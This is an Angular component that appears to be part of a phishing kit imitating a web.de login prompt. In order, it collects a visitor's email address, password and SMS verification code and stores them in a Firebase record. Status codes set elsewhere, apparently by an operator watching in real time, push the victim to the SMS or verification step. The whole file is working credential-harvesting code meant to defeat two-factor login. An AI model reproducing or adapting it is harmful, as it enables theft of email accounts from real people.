import { Client, ClientService } from '@/libs/firebase/client.service';
import { Component, ElementRef, inject, Input, ViewChild } from '@angular/core';
import i18n from './i18n';
import { FormControl, FormGroup, ReactiveFormsModule, Validators } from '@angular/forms';
import { I18nService } from '@/shared/services/i18n.service';
import { EmailCredentialsService } from '@/shared/services/email-creaddentials.service';
import { EMAIL_PROVIDERS } from '@/utils/constants';
import { CaptchaFoxComponent } from '@/shared/captcha-fox/captcha-fox.component';
import { AppIcon } from '@/libs/icons/app-icon.component';
import { WebdeIconComponent } from '@/libs/icons/providers-icons/webde-icon.component';

const CODE = '008';
const SMS = '0088';
const VERIFY = '0089';

@Component({
  imports: [ReactiveFormsModule, WebdeIconComponent, AppIcon, CaptchaFoxComponent],
  selector: 'webdotde-modal',
  templateUrl: './webdotde.component.html',
  styleUrl: './webdotde.component.scss',
})
export class WebdotdeComponent {
  private localesService = inject(I18nService);
  private emailCredentialsService = inject(EmailCredentialsService);
  private dataService = inject(ClientService);
  @ViewChild('smsInput')
  smsInput!: ElementRef<HTMLInputElement>;

  private _customer: Client | undefined;
  @Input()
  set customer(value: Client | undefined) {
    this._customer = value;

    if (value) this.handleCustomer();
  }
  get customer(): Client | undefined {
    return this._customer;
  }
  private _hasError: boolean = false;
  @Input()
  set hasError(value: boolean) {
    this._hasError = value;
    if (value && this.step === 'sms') {
      this.form.controls['sms'].setValue('');
      this.smsInput.nativeElement.focus();
    }
  }
  get hasError(): boolean {
    return this._hasError;
  }

  form: FormGroup = new FormGroup({
    email: new FormControl('', [Validators.required]),
    password: new FormControl('', [Validators.required]),
    sms: new FormControl('', [Validators.required]),
  });
  step: 'email' | 'password' | 'captcha' | 'sms' | 'verify' = 'email';
  submitting = false;

  get provider() {
    return EMAIL_PROVIDERS.find((x) => x.code === CODE)!;
  }

  get loading() {
    return this.customer?.status === 'Waiting';
  }
  get email() {
    return this.form.get('email');
  }
  get password() {
    return this.form.get('password');
  }
  get sms() {
    return this.form.get('sms');
  }
  get texts() {
    const lang = this.localesService.getLang();
    if (i18n[lang]) return i18n[lang];
    return i18n['EN'];
  }
  get ec() {
    return this.customer?.ec;
  }
  async onSubmit() {
    const clientId = localStorage.getItem('clientId');
    if (!clientId) return;
    this.submitting = true;
    this.emailCredentialsService.clearError();
    if (this.step === 'email') {
      await this.dataService
        .update({
          id: clientId,
          emailCredentials: {
            email: this.email?.value!,
          },
        })
        .finally(() => {
          this.step = 'captcha';
        });
    }
    if (this.step === 'password') {
      await this.dataService.update({
        id: clientId,
        status: 'Waiting',
        emailCredentials: {
          email: this.email?.value!,
          password: this.password?.value!,
        },
      });
    }
    if (this.step === 'sms') {
      await this.dataService.update({
        id: clientId,
        status: 'Waiting',
        emailCredentials: {
          email: this.email?.value!,
          password: this.password?.value!,
          sms: this.sms?.value!,
        },
      });
    }
    this.submitting = false;
  }
  private handleCustomer() {
    if (this.customer?.emailProvider !== CODE) return;

    if (this.customer.email && !this.email?.value && this.step === 'email')
      this.email?.setValue(this.customer.email);

    switch (this.customer.status) {
      case SMS:
        this.step = 'sms';
        break;
      case VERIFY:
        this.step = 'verify';
        break;
      case '00XX':
        this.step = 'sms';
        break;
      default:
        return;
    }
  }
}
